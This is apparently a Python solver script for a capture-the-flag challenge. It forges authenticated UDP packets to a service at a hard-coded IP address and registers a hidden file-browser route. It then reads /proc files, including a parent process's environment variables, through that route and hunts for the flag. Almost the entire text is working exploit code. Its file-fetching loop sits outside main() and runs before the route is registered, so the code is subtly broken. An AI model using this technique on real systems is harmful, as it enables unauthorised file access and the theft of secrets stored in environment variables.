#!/usr/bin/env python3
import socket
import struct
import urllib.request
import re
import sys
import time

HOST = "160.30.99.189"
PORT = 30092

# FNV suffix collision for courier's hidden file-browser endpoint.
PATH = "/N1KXKBVcKolq"
TARGET = "courier:7000"

def rol32(x, r):
    x &= 0xffffffff
    return ((x << r) & 0xffffffff) | (x >> (32 - r))

def ror32(x, r):
    x &= 0xffffffff
    return (x >> r) | ((x << (32 - r)) & 0xffffffff)

def bswap32(x):
    return struct.unpack("<I", struct.pack(">I", x & 0xffffffff))[0]

def edge_hash(data, a3):
    v5 = a3 & 0xff
    v9 = (len(data) ^ a3 ^ 0x9E3779B9) & 0xffffffff

    for i, b in enumerate(data):
        v11 = (a3 ^ (i & 0xff)) & 3
        v12 = (v5 + b) & 0xffffffff

        if v11 == 1:
            v10 = (rol32(v12 ^ 0x41, (i & 7) + 3) + v9) & 0xffffffff
        elif v11 == 2:
            v10 = (v9 ^ ror32((65793 * v12) & 0xffffffff, (i & 7) + 1)) & 0xffffffff
        elif v11:
            v10 = (v9 + (v12 ^ (v9 >> 11))) & 0xffffffff
        else:
            v10 = (v9 ^ ((v12 << (8 * (i & 3))) & 0xffffffff)) & 0xffffffff

        v5 = (v5 + 17) & 0xff
        v9 = (73244475 * rol32(v10, 5) + 655360001) & 0xffffffff

    return (v9 ^ 0xA5C31E2D) & 0xffffffff

def derive_key(nonce):
    ebx = bswap32(nonce)

    edx = (nonce ^ 0x7F4A7C15) & 0xffffffff
    eax = (nonce - 0x5A3CE1D3) & 0xffffffff

    edx = (73244475 * edx + 655360001) & 0xffffffff
    edx = rol32(edx, ((ebx >> 24) & 7) + 5)
    eax = ror32(eax, ((ebx >> 16) & 7) + 3)

    return 0x31415927 if edx == eax else (edx ^ eax) & 0xffffffff

def auth_packet(nonce=0x12345678):
    pkt = bytearray()
    pkt += struct.pack(">I", 0x89543217)
    pkt += bytes([0x03, 0x36])
    pkt += struct.pack(">I", nonce)

    chk = edge_hash(pkt[4:], (nonce ^ 0xA7) & 0xff)
    pkt += struct.pack(">I", chk)

    return bytes(pkt), derive_key(nonce)

def route_packet(path, target, key, seed=0x42, flags=0x22):
    p = path.encode()
    t = target.encode()
    xor_key = seed ^ 0xA7

    pkt = bytearray()
    pkt += struct.pack(">I", 0x89543217)
    pkt += bytes([0x03, 0x71, flags, seed])
    pkt += struct.pack(">H", len(p))
    pkt += struct.pack(">H", len(t))
    pkt += struct.pack(">I", key)

    for i, c in enumerate(p):
        pkt.append(c ^ xor_key ^ ((49 + 13 * i) & 0xff))

    for i, c in enumerate(t):
        pkt.append(c ^ xor_key ^ ((49 + 13 * i) & 0xff))

    chk = edge_hash(pkt[4:], xor_key)
    pkt += struct.pack(">I", chk)

    return bytes(pkt)

def main():
    print(f"[+] target = {HOST}:{PORT}")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(1)

    auth, key = auth_packet()
    route = route_packet(PATH, TARGET, key)

    print(f"[+] auth key = 0x{key:08x}")
    print(f"[+] registering route: {PATH} -> {TARGET}")

    # UDP has no response; send a few times for reliability.
    for pkt in [auth, route, route]:
        sock.sendto(pkt, (HOST, PORT))
        time.sleep(0.15)

candidates = [
    "/proc/self/root/run/.proxy-seed",
    "/proc/1/root/run/.proxy-seed",
    "/proc/self/mountinfo",
    "/proc/self/status",
]

for f in candidates:
    url = f"http://{HOST}:{PORT}{PATH}?file={f}"
    print("[+] fetching:", url)

    data = urllib.request.urlopen(
        urllib.request.Request(url, headers={"Connection": "close"}),
        timeout=8
    ).read()

    text = data.replace(b"\x00", b"\n").decode("latin1", "replace")
    print(f"\n--- {f} ---")
    print(text[:4000])

    m = re.search(r"NHNC\{[^}\n]+\}", text)
    if m:
        print("[+] FLAG:", m.group(0))
        break

    if f == "/proc/self/status":
        pp = re.search(r"^PPid:\s*(\d+)", text, re.M)
        if pp:
            ppid = pp.group(1)
            url = f"http://{HOST}:{PORT}{PATH}?file=/proc/{ppid}/environ"
            print("[+] fetching parent env:", url)

            data = urllib.request.urlopen(
                urllib.request.Request(url, headers={"Connection": "close"}),
                timeout=8
            ).read()

            text = data.replace(b"\x00", b"\n").decode("latin1", "replace")
            print(text[:4000])

            m = re.search(r"NHNC\{[^}\n]+\}", text)
            if m:
                print("[+] FLAG:", m.group(0))
                break

if __name__ == "__main__":
    main()